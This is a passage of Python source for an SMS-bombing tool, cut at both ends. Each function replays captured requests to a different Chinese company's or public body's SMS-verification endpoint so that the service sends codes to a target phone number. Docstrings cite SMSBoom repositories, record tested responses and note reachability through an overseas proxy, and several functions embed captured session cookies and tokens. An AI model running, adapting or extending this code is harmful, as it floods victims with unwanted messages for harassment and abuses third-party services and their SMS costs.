    data = {'user_type': 'customer', 'phone': phone, 'purpose': '2', 'smsType': '1'}
    try:
        r = sess.post(url, json=data, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Chetuoche失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Chetuoche{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('status')) == '0':
        return text
    if isinstance(j, dict):
        logger.info(f'Chetuoche：发送失败 {j.get("msg") or j.get("status")}')
    return None


def yunlizhi(tab, browser, phone, dry_run=True):
    """云励志（user-web.yunlizhi.cn）短信接口（2026-12-25 实测）

    来自 GitHub `lyplay/SMSBoom` 的 `debug/smstest_apis.json`（130 条，来源 smstest.lazy52.com），
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://user-web.yunlizhi.cn/bfs-user/customer_account/send_sms_captcha
      json {"needPic":"false","mobile":"<手机号>","smsType":"CUSTOMER_ACCOUNT_REGISTER"}
      → {"code":"2000000000","httpCode":200,"data":null,…}               成功
      → 非法号 12345: {"code":"4000008X02","httpCode":400,"msg":"手机号码格式错误…"}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'Host': 'user-web.yunlizhi.cn',
        'Connection': 'keep-alive',
        'Accept': 'application/json, text/plain, */*',
        'needDataEncrypt': 'true',
        'Authorization': 'undefined',
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781'
                       '(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF '
                       'WindowsWechat(0x6309062b) XWEB/9079'),
        'Content-Type': 'application/json',
        'Origin': 'https://a.yunlizhi.cn',
        'X-Requested-With': 'mark.via.gp',
        'Sec-Fetch-Site': 'same-origin',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Dest': 'empty',
        'Referer': 'https://a.yunlizhi.cn/',
        'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7',
    }
    url = 'https://user-web.yunlizhi.cn/bfs-user/customer_account/send_sms_captcha'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://user-web.yunlizhi.cn/', timeout=(8, 20), verify=False)
            logger.info(f'Yunlizhi dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Yunlizhi dry-run 异常 {type(e).__name__}')
        return None

    data = {'needPic': 'false', 'mobile': phone, 'smsType': 'CUSTOMER_ACCOUNT_REGISTER'}
    try:
        r = sess.post(url, json=data, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Yunlizhi失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Yunlizhi{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '2000000000':
        return text
    if isinstance(j, dict):
        logger.info(f'Yunlizhi：发送失败 {j.get("msg") or j.get("code")}')
    return None


def csice(tab, browser, phone, dry_run=True):
    """中国内燃机学会（www.csice.org.cn）短信接口（2026-12-25 实测）

    来自 GitHub `lyplay/SMSBoom` 的 `debug/github_api.json`（87 条），
    fake requests 捕获重放，纯 HTTP GET、无图形码：

      GET http://www.csice.org.cn/member/verifycode.php?signup=1&code=get&mobile=<手机号>
      → done                                                  成功
      → 非法号 12345: wrong                                   双测通过

    海外可达：新加坡代理 GET 200。
    """
    import requests

    url = 'http://www.csice.org.cn/member/verifycode.php'

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
    })

    if dry_run:
        try:
            r = sess.get('http://www.csice.org.cn/', timeout=(8, 20), verify=False)
            logger.info(f'Csice dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Csice dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={'signup': '1', 'code': 'get', 'mobile': phone},
                     timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Csice失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Csice{mask_phone(phone)}----：{text[:160]}')
    if text == 'done':
        return text
    logger.info(f'Csice：发送失败 {text[:80]}')
    return None


def baicaidi(tab, browser, phone, dry_run=True):
    """银丰集团（d36.baicaidi.com）短信接口（2026-12-25 实测）

    来自 GitHub `hkyya/SMSBoom` + `lyplay/SMSBoom` 的 api.json（265 条去重并集），
    fake requests 捕获重放，纯 HTTP POST form、无图形码：

      POST https://d36.baicaidi.com/act.php
      form m=send&lx=0&phone=<手机号>
      → {"z":1,"e":"发送成功"}                         成功
      → 非法号 12345: {"z":0,"e":"手机号格式不正确！"}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'accept': 'application/json, text/javascript, */*; q=0.01',
        'accept-language': 'zh-CN,zh;q=0.9,en;q=0.8',
        'cache-control': 'no-cache',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'pragma': 'no-cache',
        'x-requested-with': 'XMLHttpRequest',
        'Referer': 'https://d36.baicaidi.com/register.php',
    }
    url = 'https://d36.baicaidi.com/act.php'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://d36.baicaidi.com/', timeout=(8, 20), verify=False)
            logger.info(f'Baicaidi dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Baicaidi dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={'m': 'send', 'lx': '0', 'phone': phone},
                      headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Baicaidi失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Baicaidi{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('z')) == '1':
        return text
    if isinstance(j, dict):
        logger.info(f'Baicaidi：发送失败 {j.get("e") or j.get("z")}')
    return None


def saechina(tab, browser, phone, dry_run=True):
    """中国汽车工程学会（mm.sae-china.org）短信接口（2026-12-25 实测）

    来自 GitHub `hkyya/SMSBoom` + `lyplay/SMSBoom` 的 api.json（265 条去重并集），
    fake requests 捕获重放，纯 HTTP POST form、无图形码：

      POST http://mm.sae-china.org/account/signupcode.php
      form mobile=<手机号>&code=get
      → {"code":200,"message":"发送成功."}                 成功
      → 非法号 12345: {"code":100,"message":"发送失败,请稍后重试."}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'accept': '*/*',
        'accept-language': 'zh-CN,zh;q=0.9,en;q=0.8',
        'cache-control': 'no-cache',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'pragma': 'no-cache',
        'x-requested-with': 'XMLHttpRequest',
        'Referer': 'http://mm.sae-china.org/account/signup.php',
    }
    url = 'http://mm.sae-china.org/account/signupcode.php'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('http://mm.sae-china.org/', timeout=(8, 20), verify=False)
            logger.info(f'Saechina dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Saechina dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={'mobile': phone, 'code': 'get'}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Saechina失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Saechina{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '200':
        return text
    if isinstance(j, dict):
        logger.info(f'Saechina：发送失败 {j.get("message") or j.get("code")}')
    return None


def pwma(tab, browser, phone, dry_run=True):
    """美国私人财富管理协会（www.pwma.org.cn）短信接口（2026-12-25 实测）

    来自 GitHub `hkyya/SMSBoom` + `lyplay/SMSBoom` 的 api.json（265 条去重并集），
    fake requests 捕获重放，纯 HTTP POST form、无图形码：

      POST https://www.pwma.org.cn/captcha.php?rec=sms
      form telphone=<手机号>&sms_token=efa6b32e
      → success                                                     成功
      → 非法号 12345: 手机号不能为空，且注意正确输入                 双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'accept': '*/*',
        'accept-language': 'zh-CN,zh;q=0.9,en;q=0.8',
        'cache-control': 'no-cache',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'pragma': 'no-cache',
        'x-requested-with': 'XMLHttpRequest',
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Referer': 'https://www.pwma.org.cn/user.php?rec=register',
    }
    url = 'https://www.pwma.org.cn/captcha.php?rec=sms'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://www.pwma.org.cn/', timeout=(8, 20), verify=False)
            logger.info(f'Pwma dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Pwma dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={'telphone': phone, 'sms_token': 'efa6b32e'},
                      headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Pwma失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Pwma{mask_phone(phone)}----：{text[:160]}')
    if text == 'success':
        return text
    logger.info(f'Pwma：发送失败 {text[:80]}')
    return None


def ddwj(tab, browser, phone, dry_run=True):
    """当代文具（m.ddwj.com.cn）短信接口（2026-12-25 实测）

    来自 GitHub `hkyya/SMSBoom` + `lyplay/SMSBoom` 的 api.json（265 条去重并集），
    fake requests 捕获重放，纯 HTTP POST form、无图形码：

      POST https://m.ddwj.com.cn/user.php?act=send_mobile_code
      form mobile=<手机号>&mobile_captcha=
      → {"error":"","content":"发送成功！"}                     成功
      → 非法号 12345: {"error":1,"content":"…手机号码格式错误…"}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'accept': 'text/plain, */*; q=0.01',
        'accept-language': 'zh-CN,zh;q=0.9,en;q=0.8',
        'cache-control': 'no-cache',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'pragma': 'no-cache',
        'x-requested-with': 'XMLHttpRequest',
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
        'Referer': 'https://m.ddwj.com.cn/user.php',
    }
    url = 'https://m.ddwj.com.cn/user.php?act=send_mobile_code'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://m.ddwj.com.cn/', timeout=(8, 20), verify=False)
            logger.info(f'Ddwj dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Ddwj dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, data={'mobile': phone, 'mobile_captcha': ''},
                      headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Ddwj失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Ddwj{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and j.get('error') in ('', None) and '成功' in str(j.get('content', '')):
        return text
    if isinstance(j, dict):
        logger.info(f'Ddwj：发送失败 {j.get("content") or j.get("error")}')
    return None


def weimob(tab, browser, phone, dry_run=True):
    """微盟（account.weimob.com）登录短信接口（2026-12-25 实测）

    来自 GitHub `hkyya/SMSBoom` + `lyplay/SMSBoom` 的 api.json（265 条去重并集）中
    双测通过未用的余量，纯 HTTP POST JSON、无图形码：

      POST https://account.weimob.com/v2/api/console/getCodeRs
      json {"zone":"0086","phoneNumber":"<手机号>","pageName":"codeLogin"}
      → {"errcode":0,"errmsg":"","data":{"rs":"1"}}       成功
      → 非法号 12345: {…,"data":{"rs":"0"}}                 双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'accept': '*/*',
        'accept-language': 'zh-CN,zh;q=0.9,en;q=0.8',
        'cache-control': 'no-cache',
        'content-type': 'application/json; charset=utf-8',
        'pragma': 'no-cache',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'weimob-country': 'CN',
        'weimob-language': 'zh',
        'x-apm-conversation-id': 'e2c063f4-700f-03d8-33a5-5931e7642c',
        'cookie': ('rprm_cuid_time=1759238235264; rprm_cuid=238235264pv5901t98qc; '
                   'rprm_uuid=238235264pv5901t98qc; weimobLang=zh; weimobCountry=CN; '
                   'USER_LOGIN_AB=4763169.0; saas.console.session=s%3A2OE6-7aPYObiELDRHVInFQ7V8V7WGltl.'
                   'YbHWnvFiAKUFOjOIX%2BjdvEgN6PNiV%2BMO7r7KRFYVsvw; '
                   'rprm_appShowId2=-ml5xh7exaltbz4lhlhj'),
        'Referer': 'https://account.weimob.com/codeLogin',
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
    }
    url = 'https://account.weimob.com/v2/api/console/getCodeRs'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://account.weimob.com/', timeout=(8, 20), verify=False)
            logger.info(f'Weimob dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Weimob dry-run 异常 {type(e).__name__}')
        return None

    data = {'zone': '0086', 'phoneNumber': phone, 'pageName': 'codeLogin'}
    try:
        r = sess.post(url, json=data, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Weimob失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Weimob{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict):
        d = j.get('data')
        if isinstance(d, dict) and str(d.get('rs')) == '1':
            return text
    if isinstance(j, dict):
        logger.info(f'Weimob：发送失败 {j.get("errmsg") or j.get("errcode")}')
    return None


def xz110(tab, browser, phone, dry_run=True):
    """徐州卫健委（wjw.xz110.gov.cn）短信接口（2026-12-25 实测）

    来自 GitHub `hkyya/SMSBoom` + `lyplay/SMSBoom` 的 api.json（265 条去重并集）中
    双测通过未用的余量，纯 HTTP POST form、无图形码：

      POST http://wjw.xz110.gov.cn/wm_wjw/index.php/user/authentSms/?
      form openid=oU0hswLvSOn8y2HyGanj1fPvU6pY&mobile=<手机号>
      → {"errCode":0,"errMessage":"","data":""}        成功
      → 非法号 12345: HTTP 500                           双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'Host': 'wjw.xz110.gov.cn',
        'Connection': 'keep-alive',
        'X-Requested-With': 'XMLHttpRequest',
        'User-Agent': ('Mozilla/5.0 (Linux; Android 13; V2148A Build/TP1A.220624.014; wv) '
                       'AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/130.0.6723.103 '
                       'Mobile Safari/537.36 XWEB/1300149 MMWEBSDK/20240802 MMWEBID/6569 '
                       'MicroMessenger/8.0.53.2740(0x2800353F) WeChat/arm64 Weixin NetType/WIFI '
                       'Language/zh_CN ABI/arm64'),
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'Origin': 'http://wjw.xz110.gov.cn',
        'Referer': 'http://wjw.xz110.gov.cn/wm_wjw/index.php/user/authent_infoview?jump=jqtxz',
        'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7',
        'Cookie': 'auth_sms_timestamp=1734689927017; PHPSESSID=3mjqqll69igmjds0j5fes00cm3',
    }
    url = 'http://wjw.xz110.gov.cn/wm_wjw/index.php/user/authentSms/'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('http://wjw.xz110.gov.cn/', timeout=(8, 20), verify=False)
            logger.info(f'Xz110 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Xz110 dry-run 异常 {type(e).__name__}')
        return None

    data = {'openid': 'oU0hswLvSOn8y2HyGanj1fPvU6pY', 'mobile': phone}
    try:
        r = sess.post(url, data=data, headers=headers, timeout=(8, 45), verify=False)
    except Exception as e:
        logger.info(f'Xz110失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Xz110{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('errCode')) == '0':
        return text
    if isinstance(j, dict):
        logger.info(f'Xz110：发送失败 {j.get("errMessage") or j.get("errCode")}')
    return None


def m95303(tab, browser, phone, dry_run=True):
    """95303（m.95303.com）短信接口（2026-12-26 实测）

    来自 GitHub `ottocsb/sms_boom_r` 的 api.json（46 条），
    fake requests 捕获重放，纯 HTTP GET、无图形码：

      GET https://m.95303.com/api/OrderYx/GetCodeBySMS?mobile=<手机号>&_=1626625066773
      → {"code":0,"message":"成功！","data":null,"c_token":null}      成功
      → 非法号 12345: {"code":1,"message":"手机号错误，请检查输入"}    双测通过

    海外可达：新加坡代理 GET 200。
    """
    import requests

    url = 'https://m.95303.com/api/OrderYx/GetCodeBySMS'

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
    })

    if dry_run:
        try:
            r = sess.get('https://m.95303.com/', timeout=(8, 20), verify=False)
            logger.info(f'M95303 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'M95303 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.get(url, params={'mobile': phone, '_': '1626625066773'},
                     timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'M95303失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----M95303{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '0':
        return text
    if isinstance(j, dict):
        logger.info(f'M95303：发送失败 {j.get("message") or j.get("code")}')
    return None


def tiangong(tab, browser, phone, dry_run=True):
    """天工（api.tiangong.cn）登录短信接口（2026-12-26 实测）

    来自 GitHub `ottocsb/sms_boom_r` 的 api.json（46 条），
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://api.tiangong.cn/usercenter/v1/sms/code
      json {"scene":"login","phone":"<手机号>"}  + K-Client-Id: 200004
      → {"code":0,"msg":"请求成功","data":{},"request_id":…}      成功
      → 非法号 12345: {"code":6000,"msg":"发送验证码失败"}        双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36'),
        'Content-Type': 'application/json',
        'Referer': 'https://sso.tiangong.cn/',
        'Cookie': ('UM_distinctid=18b4c261b7fef-0838ee2dd82d32-26031d51-100200-18b4c261b80502; '
                   'k_device_hash=62f1380213bc8b784983aae3ddc2f996'),
        'K-Client-Id': '200004',
    }
    url = 'https://api.tiangong.cn/usercenter/v1/sms/code'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api.tiangong.cn/', timeout=(8, 20), verify=False)
            logger.info(f'Tiangong dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Tiangong dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json={'scene': 'login', 'phone': phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Tiangong失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Tiangong{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '0':
        return text
    if isinstance(j, dict):
        logger.info(f'Tiangong：发送失败 {j.get("msg") or j.get("code")}')
    return None


def lddgo(tab, browser, phone, dry_run=True):
    """LDDGO GAuth（openapi.lddgo.net）短信接口（2026-12-26 实测）

    来自 GitHub `ottocsb/sms_boom_r` 的 api.json（46 条），
    fake requests 捕获重放，纯 HTTP POST JSON、无图形码：

      POST https://openapi.lddgo.net/base/gauth/api/v1/SendSmsCode
      json {"phone":"<手机号>"}
      → {"code":0,"msg":null,"data":""}                       成功
      → 非法号 12345: {"code":5500,"msg":"短信发送产生了错误"}  双测通过

    海外可达：新加坡代理 POST 200。
    """
    import requests

    headers = {
        'Referer': 'https://gauth.lddgo.net/',
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36'),
        'Content-Type': 'application/json',
    }
    url = 'https://openapi.lddgo.net/base/gauth/api/v1/SendSmsCode'

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://openapi.lddgo.net/', timeout=(8, 20), verify=False)
            logger.info(f'Lddgo dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Lddgo dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.post(url, json={'phone': phone}, headers=headers,
                      timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Lddgo失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Lddgo{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('code')) == '0':
        return text
    if isinstance(j, dict):
        logger.info(f'Lddgo：发送失败 {j.get("msg") or j.get("code")}')
    return None


def sfexpress(tab, browser, phone, dry_run=True):
    """顺丰同城（shopic.sf-express.com）短信接口（2026-12-26 实测）

    来自 GitHub Pages `shenan666.github.io/smsbomber` 的 apiRequests 列表（200 条，2025），
    fake requests 捕获重放，纯 HTTP GET、无图形码：

      GET https://shopic.sf-express.com/user/crm/auth/sendUserCode
          ?STOKEN=&UID=&USS=123&cityId=652900000&cityName=阿克苏地区&userPhone=<手机号>&uss=123
      → {"data":{"sendVoiceCode":false,"isNeedGraph":false},"errno":0,"errmsg":"操作成功",…}  成功
      → 非法号 12345: {"data":{"isNeedGraph":true},"errno":0,…}                                双测通过

    海外可达：新加坡代理 GET 200。
    """
    import requests

    url = 'https://shopic.sf-express.com/user/crm/auth/sendUserCode'

    sess = requests.Session()
    sess.trust_env = False
    sess.headers.update({
        'Accept': 'application/json',
        'User-Agent': ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                       '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'),
    })

    if dry_run:
        try:
            r = sess.get('https://shopic.sf-express.com/', timeout=(8, 20), verify=False)
            logger.info(f'Sfexpress dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'Sfexpress dry-run 异常 {type(e).__name__}')
        return None

    params = {
        'STOKEN': '', 'UID': '', 'USS': '123', 'cityId': '652900000',
        'cityName': '阿克苏地区', 'userPhone': phone, 'uss': '123',
    }
    try:
        r = sess.get(url, params=params, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'Sfexpress失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or '').strip()
    logger.info(f'----Sfexpress{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    if isinstance(j, dict) and str(j.get('errno')) == '0':
        d = j.get('data')
        if isinstance(d, dict) and d.get('isNeedGraph') is False:
            return text
    if isinstance(j, dict):
        logger.info(f'Sfexpress：发送失败 {j.get("errmsg") or j.get("errno")}')
    return None


def shifou(tab, browser, phone, dry_run=True):
    """世否科技（mplay-api.shifoukeji.com）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_133，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"Accept": "application/json, text/plain, */*", "User-Agent": "Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36", "Content-Type": "application/json", "Origin": "https://fr-static.fafuruidj.com", "X-Requested-With": "com.farui.esports", "Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "cors", "Sec-Fetch-Dest": "empty", "Referer": "https://fr-static.fafuruidj.com/", "Accept-Encoding": "gzip, deflate", "Accept-Language": "zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7"}
    payload = _json.loads("{\"phone\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://mplay-api.shifoukeji.com/', timeout=(8, 20), verify=False)
            logger.info(f'世否科技 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'世否科技 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', 'https://mplay-api.shifoukeji.com/api/sms', params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'世否科技失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----世否科技{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'世否科技：发送失败 {str(j)[:120]}')
    return None


def mpsj(tab, browser, phone, dry_run=True):
    """芒果数据（jy.mpsj99.com）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_134，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"device-id": "android_0c53c6db35dc0fb4", "token": "", "user-agent": "Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0", "Content-Type": "application/json", "Accept-Encoding": "gzip", "Cookie": "SERVERID=b999b91d448b2f0996831281c28c4a8f|1789088412|1789088410"}
    payload = _json.loads("{\"event\": \"mobilelogin\", \"mobile\": \"19900000000\"}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://jy.mpsj99.com/', timeout=(8, 20), verify=False)
            logger.info(f'芒果数据 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'芒果数据 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', 'https://jy.mpsj99.com/api/sms/send', params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'芒果数据失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----芒果数据{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '1'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'芒果数据：发送失败 {str(j)[:120]}')
    return None


def lsym(tab, browser, phone, dry_run=True):
    """lsym科技（api-bus.lsym.cn）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_145，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

    headers = {"user-agent": "Dart/3.8 (dart:io)", "systemtimestamp": "1788700428", "businessside": "2", "version": "1.0.0", "accept-encoding": "gzip", "channel": "22", "systemsign": "c695aa0dd346dff29f51dde1d87ae236a4496967", "x-trace-id": "eee7299d-5cb4-49a6-a905-413e984ff6f1", "content-type": "application/json", "x-app-version": "1.6.4"}
    payload = _json.loads("{\"phone\": \"19900000000\", \"codeEnum\": 1}".replace("19900000000", phone))
    qparams = None

    sess = requests.Session()
    sess.trust_env = False

    if dry_run:
        try:
            r = sess.get('https://api-bus.lsym.cn/', timeout=(8, 20), verify=False)
            logger.info(f'lsym科技 dry-run 站点状态 {r.status_code}')
        except Exception as e:
            logger.info(f'lsym科技 dry-run 异常 {type(e).__name__}')
        return None

    try:
        r = sess.request('POST', 'https://api-bus.lsym.cn/sam/phone/send/code', params=qparams, json=payload, headers=headers, timeout=(8, 25), verify=False)
    except Exception as e:
        logger.info(f'lsym科技失败：请求异常 {type(e).__name__}: {e}')
        return None
    text = (r.text or "").strip()
    logger.info(f'----lsym科技{mask_phone(phone)}----：{text[:160]}')
    try:
        j = r.json()
    except Exception:
        j = None
    try:
        ok = j is not None and str(j.get('code')) == '200'
    except Exception:
        ok = False
    if ok:
        return text
    logger.info(f'lsym科技：发送失败 {str(j)[:120]}')
    return None


def chint(tab, browser, phone, dry_run=True):
    """正泰（taichi.chint.com:6443）短信接口（2026-12-26 实测）

    来自 GitHub `joyear08/sms-boom` 的 sms.py 捕获重放 send_146，纯 HTTP POST、无图形码。
    """
    import json as _json

    import requests

